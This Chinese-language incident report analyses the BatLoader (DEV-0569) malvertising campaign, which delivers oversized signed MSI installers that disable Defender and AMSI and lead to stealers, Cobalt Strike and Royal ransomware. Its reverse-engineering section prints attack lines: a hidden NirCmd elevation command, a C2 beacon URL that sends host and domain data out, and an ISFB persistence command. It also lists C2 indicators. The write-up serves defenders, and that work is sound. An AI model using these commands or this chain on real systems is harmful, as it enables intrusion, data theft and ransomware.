# [事件] BatLoader（DEV-0569）Google Ads仿冒软件百兆MSI投毒

* **攻击类型**：高危权限诱导 · 恶意搜索广告（Malvertising / Google Ads + Keitaro TDS）与网站联系表单仿冒热门软件官网，诱导运行百兆签名 MSI 安装包并篡改 UAC、禁用防护后投放窃密木马与勒索软件
* **活跃时间与地区**：2022 年 2 月（Mandiant 首次披露 BatLoader）→ 2022 年 4 月（ZLoader 遭执法打击后切换多载荷分发模式）→ 2022 年 8–11 月（微软监测到假冒软件下载站、GitHub/OneDrive 托管及 Google Ads 竞价投毒，并于 2022 年 11 月 17 日披露、2023 年 4 月将 DEV-0569 更名为 Storm-0569）→ 2022 年 9–11 月及 2023 年初（eSentire TRU 在消费服务、零售、电信、非营利组织以及保险、咨询、医疗、印刷等行业捕获两波 BatLoader 战役，于 2023 年 3 月 30 日发布完整技术分析）。主要波及欧美及全球企业与个人 Windows 主机。
* **涉事软件与样本**：
  * **威胁组织与恶意家族**：DEV-0569 / Storm-0569；第一阶段下载器 BatLoader（亦作 BATLOADER）；后续载荷包括 ISFB / Gozi / Ursnif（银行木马）、Vidar Stealer（Botnet 1259, v54.7）、Redline Stealer、SystemBC RAT、Cobalt Strike Beacon（含 `installv2.dll`）、Syncro RMM（远控驻留）及 Royal 勒索软件（Ransomware）。
  * **伪装软件与诱饵载体**：仿冒 TeamViewer、Zoom、AnyDesk（仿冒域 `anydeskos[.]com`）、FileZilla、Adobe Flash Player、Microsoft Teams、LogMeIn 安装器或 VHD 虚拟磁盘文件；百兆 `.msi` 内部混杂 `NovaPDF 11` 组件（释放至 `C:\Program Files (x86)\Softland\novaPDF 11\Tools`）、`NordVPNSetup.exe` 与垃圾填充文件以超越 100MB 体积阈值。
  * **滥用代码签名证书**：第一波战役签名 `"Kancelaria Adwokacka Adwokat Aleksandra Krzemińska"`；第二波战役签名 `"Tax In Cloud sp. z o.o."`。
  * **投毒基础设施与 C2**：
    * 流量过滤与仿冒页：Keitaro TDS（按 IP/设备筛选访客，规避安全沙箱 IP 段）、`anydeskos[.]com`、滥用 GitHub 与 OneDrive 仓库。
    * BatLoader C2：`updatea1[.]com`、`updateea1[.]com`、`cloudupdatesss[.]com`、`clouds222[.]com`、`externalchecksso[.]com`、`internalcheckssso[.]com`。
    * Ursnif/ISFB C2：`trackingg-protectioon.cdn1.mozilla[.]net`、`45.8.158[.]104`、`188.127.224[.]114`、`weiqeqwns[.]com`、`wdeiqeqwns[.]com`、`weiqeqwens[.]com`、`weiqewqwns[.]com`、`iujdhsndjfks[.]com`、`siwdmfkshsgw[.]com`、`Ijduwhsbvk[.]com`（Botnet ID `10101`、Server ID `50`、Key `T3H5l6EZGEh6GkB5`）。
    * Vidar Stealer：`t[.]me/trampapanam`、`nerdculture[.]de/@yoxhyp`。
    * SystemBC C2：`188.127.224.46:4251`、`hgfiudtyukjnio[.]com`；Cobalt Strike C2：`139.60.161[.]74`；Redline C2：`176.113.115[.]10`。
  * **样本哈希（MD5）**：
    * 第二波 BatLoader MSI 安装包（签名 `Tax In Cloud sp. z o.o.`）：`099483061f8321e70ce86c9991385f48`
    * 释放下载器 `avolkov.exe`（基于 libcurl 7.85.0）：`d41e0fee0ec6c2e3da56a6dcf53607da`
    * 解包后 ISFB/Ursnif 载荷 `d2ef5.exe`（约 540 KB）：`3aaf34ffbe45e4f54b37392ad1afe9a5`
    * SystemBC RAT：`8ea797eb1796df20d4bdcadf0264ad6c`
    * Cobalt Strike `installv2.dll`：`4a6898a4584fdfb34bbeefc77bc882c4`
  * **提权、免杀与高危权限变更**：合法工具 `NirCmd`（`nircmd.exe`）、`NSudo`（`Nsudo.exe`）、GnuPG（解密 `.gpg` 载荷，密码 `105b`）；触发 UAC 提权弹窗（`getadmin.vbs`）后将管理员 UAC 改为免验证放行；添加 Windows Defender 路径与扩展名排除项并关闭通知；删除 AMSI `IOfficeAntiVirus` 注册表项；禁用任务管理器、命令提示符（CMD）、注册表编辑器与「运行（Run）」命令，并修改显示器息屏（30 分钟）与电源休眠超时（3000 分钟 / 50 小时）。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：Google Ads 竞价截流与联系表单诱饵投递

* **行为序列与强迫交互**：
  1. **搜索广告与 TDS 分流（2022 年 9–11 月主流路径）**：受害者在搜索引擎检索 Zoom、TeamViewer、AnyDesk、FileZilla 或 LogMeIn 等高频办公/远控软件安装包时，点击置顶投放的 Google Ads 恶意广告。广告链接首先跳转至合法流量分发系统 Keitaro TDS，由后台脚本核验访客 IP 段与设备特征——若命中已知安全沙箱 IP 或不符合目标画像则重定向至真实官网；若命中真实潜在受害者，则重定向至 1:1 高仿的软件下载着陆页（如 `anydeskos[.]com` 或伪装 TeamViewer 页面）。
  2. **联系表单社工诱骗（2022 年 9 月并行路径）**：针对特定企业目标，DEV-0569 绕过邮件网关防护，直接通过目标企业官网公开的「联系我们（Contact Form）」表单投递冒充国家金融监管机构（National Financial Authority）的来信；一旦目标员工通过邮件回复跟进，攻击者随即在回信中附带指向 GitHub 或 OneDrive 托管的 BatLoader 下载链接。
* **真实诱骗原话 / 界面文案**：

> **【假冒 TeamViewer 下载着陆页界面文案】**
> * 标题与卖点列表：`"TeamViewer for Windows"`（直译：「Windows 版 TeamViewer」）· `"1. Establish incoming and outgoing connections between devices"` / `"2. Real-time remote access and support"` / `"3. Collaborate online, participate in meetings, and chat with others"`
> * 主下载按钮：`"Download 64-bit Version"`（直译：「下载 64 位版本」） / `"Download 32-bit Version"`（直译：「下载 32 位版本」）
> * 底部引导栏目：`"Check out additional TeamViewer remote desktop support and collaboration downloads"`（直译：「查看其他 TeamViewer 远程桌面支持与协作下载」）· `"TeamViewer QuickSupport"` / `"TeamViewer Host"`
>
> **【原文转述话术（官网联系表单冒充监管机构）】**
> * 据微软安全团队披露，DEV-0569 在 2022 年 9 月的投毒活动中通过目标组织官网的联系表单发送消息，冒充国家金融监管机构（posing as a national financial authority）；当受访目标通过邮件回复后，攻击者在回复邮件中嵌入托管于 GitHub 或 OneDrive 的 BatLoader 下载链接。

![阶段 1 实景（报告原图）：DEV-0569 搭建的假冒 TeamViewer 官网下载着陆页，提供 64 位与 32 位下载按钮诱导获取 BatLoader](../../assets/report_screenshots/p1_perm/www-microsoft-com-4468c34d2c_8a068e87.png)

#### 阶段 2：诱导下载并运行百兆合法签名 MSI 安装包

* **行为序列与强迫交互**：
  1. 受害者点击着陆页下载按钮后，获取到超过 **100MB** 的 `.msi` 安装包（或伪装成合法软件的 `.vhd` 虚拟磁盘文件）。攻击者在 `.msi` 内部刻意打包正版 `NovaPDF 11` 组件、`NordVPNSetup.exe` 及大量垃圾文件，将安装包体积人为膨胀至 100MB 以上，借此直接绕过多数安全产品与云端沙箱的文件大小上传限制。
  2. 该 `.msi` 携带由正规代码签名证书签发的有效数字签名（第一波为 `"Kancelaria Adwokacka Adwokat Aleksandra Krzemińska"`，第二波为 `"Tax In Cloud sp. z o.o."`），大幅降低 Windows SmartScreen 与终端用户对未知安装程序的警惕。
  3. 受害者双击运行安装程序后，安装包一方面将 `NovaPDF 11` 与 `NordVPNSetup.exe` 等诱饵文件释放至 `C:\Program Files (x86)\Softland\novaPDF 11\Tools` 掩人耳目，另一方面静默触发恶意执行链：
     * **第一波链路**：利用 MSI `CustomAction` 表中的 `AI_DATA_SETTER` 自定义动作，通过隐藏窗口的 PowerShell / `pwsh.exe` 执行内联脚本，从 C2 下载 `update.bat` 至 `%APPDATA%\Roaming`。
     * **第二波链路**：MSI 跳过内联 PowerShell，改为直接在 `AppData\Local\SetupProject1` 释放基于 `libcurl 7.85.0` 编译的二进制下载器 `avolkov.exe` 并写入注册表路径，由 `avolkov.exe` 从 C2 拉取 `newtest.bat` 接管后续加载。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：UAC 提权诱点与批处理/NSudo 系统防护全面解除

* **行为序列与强迫交互**：
  1. 批处理脚本 `update.bat`（或 `newtest.bat`）从 C2 拉取 `requestadmin.bat` 与合法命令行工具 `nircmd.exe`，并调用 `nircmd elevatecmd exec hide "requestadmin.bat"` 隐藏命令行界面尝试以管理员或 `SYSTEM` 权限运行。
  2. 在第一波战役中，`runanddelete.bat` 在 `%TEMP%` 目录生成 `getadmin.vbs` 请求提升权限执行核心载荷 `d2ef5.exe`，此时系统会向受害者弹出一次标准的 Windows 用户账户控制（UAC）提示框要求确认「允许此应用对你的设备进行更改」；由于受害者正处于安装所谓 TeamViewer/Zoom 的预期流程中，极易顺手点击确认放行。
  3. 获得高权限后，恶意脚本立即对端侧安全与系统工具实施深度破坏：
     * 将 `%APPDATA%`、`%USERPROFILE%\`、`%TEMP%`、`C:\Windows\*` 路径及 `.exe`、`.dll`、`.ps1` 扩展名全部加入 Windows Defender 排除列表，并禁用 Windows Defender 通知；
     * 递归删除注册表 `HKLM\SOFTWARE\Microsoft\AMSI\Providers\{2781761E-28E0-4109-99FE-B9D127C57AFE}` 下的 `IOfficeAntiVirus` 提供程序以致盲下载文件扫描；
     * 下载并运行开源提权工具 `NSudo`（`Nsudo.exe`），修改 Windows UAC 策略使管理员操作不再触发身份验证或同意提示（Consent Prompt）；
     * 禁用任务管理器（Task Manager）、命令提示符（CMD）、Windows 注册表工具与「运行（Run）」对话框，阻碍用户手工排查；
     * 修改电源管理策略，将显示器关闭设为 30 分钟而系统休眠延迟拉长至 3000 分钟（50 小时），确保持久在线。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（UAC 授权窗口触发）】**
> * 据 eSentire 报告披露，`runanddelete.bat` 在 `%TEMP%` 目录创建 `getadmin.vbs` 脚本以管理员权限启动 `d2ef5.exe` 时，系统会弹出标准 Windows UAC 提示框（an alert prompt from User Account Control），诱导正在安装仿冒软件的用户点击允许程序更改设备设置。

#### 阶段 4：内网域控画像筛选与窃密木马/勒索通道投递

* **行为序列与强迫交互**：
  1. `scripttodo.ps1`（第二波演进为 `user.ps1` 与 `ru.ps1`）安装开源加密工具 `GnuPG` 并开始收集主机环境画像：枚举当前登录域名、用户名、管理员组 SID（`S-1-5-32-544`）、主机名以及 ARP 缓存表中 `192.`、`10.`、`.172` 内网网段条目数量（`$IP_count`），同时运行 `checkav.ps1` 扫描已安装的杀软列表一并回传 C2。
  2. 载荷按环境价值分层下发：若主机处于 `WORKGROUP` 工作组且内网 ARP 主机数少于 2 个，脚本仅拉取加密载荷 `d2ef5.exe.gpg`（ISFB/Ursnif）与 `p9d2s.exe.gpg`（Vidar Stealer）收割个人资产；若目标处于企业域环境（非 `WORKGROUP` 且内网 ARP 条目大于 2），则额外拉取 `d655.dll.gpg`（Cobalt Strike Beacon）、`f827.exe.gpg`（Syncro RMM 远控持久化代理）及 `shutdowni.bat`。
  3. 脚本遍历 `%APPDATA%` 目录下全部 `.gpg` 文件使用硬编码口令 `105b` 解密并启动（部分 Cobalt Strike DLL 通过 `rundll32.exe` 调用导出序号 `SRANdomsrt` 启动，SystemBC RAT 则以互斥体 `wow64` 与每 2 分钟执行一次的计划任务建立 SOCKS5 反向代理通道）。
  4. 最终，Vidar Stealer 窃取浏览器账密、Cookie、文档与桌面截图压缩回传；ISFB/Ursnif 注入 `explorer.exe` 窃取 Thunderbird/Outlook 邮箱凭据及加密钱包并禁用 HTTP/2 与 SPDY 实施浏览器中间人劫持；Cobalt Strike 与 Syncro RMM 则充当初始访问代理（Access Broker），将高价值企业内网转交 Royal 勒索软件团伙实施人工横向渗透与勒索加密。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **MSI `CustomAction` 与 `NirCmd` 隐藏提权调用**：
  * 第一波 MSI 在 `CustomAction` 表 `AI_DATA_SETTER` 动作下调用 `pwsh.exe` 隐藏窗口拉取 `update.bat`，随后 `update.bat` 调用 `NirCmd` 隐藏执行权限篡改批处理：
```bat
nircmd elevatecmd exec hide "requestadmin.bat"
```
* **环境画像条件回传与 GnuPG 分级载荷接口**：
  * `scripttodo.ps1` 将内网 ARP 数量、域名与主机名拼接至 C2 请求参数，决定是否下发企业内网横向渗透套件（Cobalt Strike + Syncro RMM + SystemBC）：
```powershell
"https://<C2 Server>/g5i0nq/index/d2ef590c0310838490561a205469713d/?servername=msi&arp=" + $IP_count + "&domain=" + $UserDomain + "&hostname=" + $UserPCname
```
  * 下载至 `%APPDATA%` 的 `.gpg` 载荷（`d2ef5.exe.gpg`、`p9d2s.exe.gpg`、`d655.dll.gpg`、`f827.exe.gpg`）均由脚本内置密码 `105b` 调用 GnuPG 批量解密。
* **ISFB/Ursnif 无文件注册表驻留与 `explorer.exe` 进程注入**：
  * ISFB 在 `HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run` 下使用内置词表随机组合键值名（如 `VirtualStop`）指向 LNK 快捷方式，再借 PowerShell 读取 `HKEY_CURRENT_USER\Software\AppDataLow\Software\Microsoft\<registry_value>`（如 `TestMouse`）加载二进制载荷：
```bat
cmd /c start C:\Users\<username>\VirtualStop.lnk -ep unrestricted -file C:\Users\<username>\CollectMirrow.ps1
```
  * 加载脚本通过 `OpenThread`、`VirtualAlloc`、`QueueUserAPC` 配合 `SleepEx` 触发警报态 APC 注入 `explorer.exe`，同时在内存中使用从 `GetSystemTimeAsFileTime` 与硬编码常量 `0x81b8e7da` 派生的密钥解密 `.bss` 节中的加密配置，并通过禁用 SPDY/HTTP2（`--use-spdy=off --disable-http2`、`user_pref("network.http.spdy.enabled", false);`）为浏览器中间人（MitB）流量篡改扫清压缩障碍。
* **SystemBC RAT 完整性级别判定与双轨驻留**：
  * 检查互斥体 `wow64` 与进程完整性级别（比对 `1000`，即 `SECURITY_MANDATORY_LOW_RID` / `S-1-16-0`）：若不为低完整性则创建每 2 分钟运行一次的计划任务 `wow64.exe`（参数 `start`），并向 `188.127.224.46:4251` 或 `hgfiudtyukjnio[.]com` 建立 SOCKS5 代理隧道，支持远端执行 `.ps1`、`.bat`、`.vbs`、`.exe`。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [DEV-0569 finds new ways to deliver Royal ransomware, various payloads - Microsoft](https://www.microsoft.com/en-us/security/blog/2022/11/17/dev-0569-finds-new-ways-to-deliver-royal-ransomware-various-payloads)
  * [Threat Intelligence Malware Analysis: BatLoader - eSentire](https://www.esentire.com/blog/esentire-threat-intelligence-malware-analysis-batloader)
